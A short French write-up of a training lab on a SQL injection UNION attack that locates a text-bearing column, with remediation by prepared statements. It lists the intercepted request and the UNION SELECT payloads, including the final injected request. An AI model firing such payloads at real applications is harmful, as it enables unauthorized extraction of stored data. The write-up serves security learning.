# Writeup - Lab 04 : SQL Injection UNION attack, finding a column containing text

## 1. Objectif
Identifier la colonne de la table d'origine qui accepte et affiche des données de type texte.

## 2. L'attaque
- **Requête interceptée :** `GET /filter?category=Gifts`
- **Payload testé (colonne 1) :** `' UNION SELECT 'abc', NULL, NULL--` (Erreur 500)
- **Payload testé (colonne 2) :** `' UNION SELECT NULL, 'abc', NULL--` (Succès)
- **Payload final envoyé :** `GET /filter?category=Gifts' UNION SELECT NULL, '4mUEW0', NULL-- HTTP/2`
<img width="2932" height="1585" alt="Screenshot 2026-12-08 121553" src="https://github.com/user-attachments/assets/ea8ebad0-5b3d-487a-bfeb-be72c996474d" />
<img width="2792" height="1812" alt="Screenshot 2026-12-08 125759" src="https://github.com/user-attachments/assets/72c246ef-f2a1-4826-bb9f-cc08f8b53a85" />

## 3. Analyse et Compréhension
Après avoir trouvé 3 colonnes (Lab 3), nous devons trouver laquelle accepte du texte. 
Les colonnes 1 et 3 renvoient une erreur 500 (elles attendent des nombres). La colonne 2 affiche le texte 'abc'. 
Le lab nous a demandé d'afficher la chaîne '4mUEW0'. En la plaçant dans la 2ème colonne, le serveur l'a affichée sur la page.

## 4. Impact Fintech
L'attaquant sait maintenant exactement où injecter ses commandes pour extraire du texte (noms de comptes, numéros de téléphone, etc.).

## 5. Remédiation
Requêtes paramétrées (Prepared Statements).
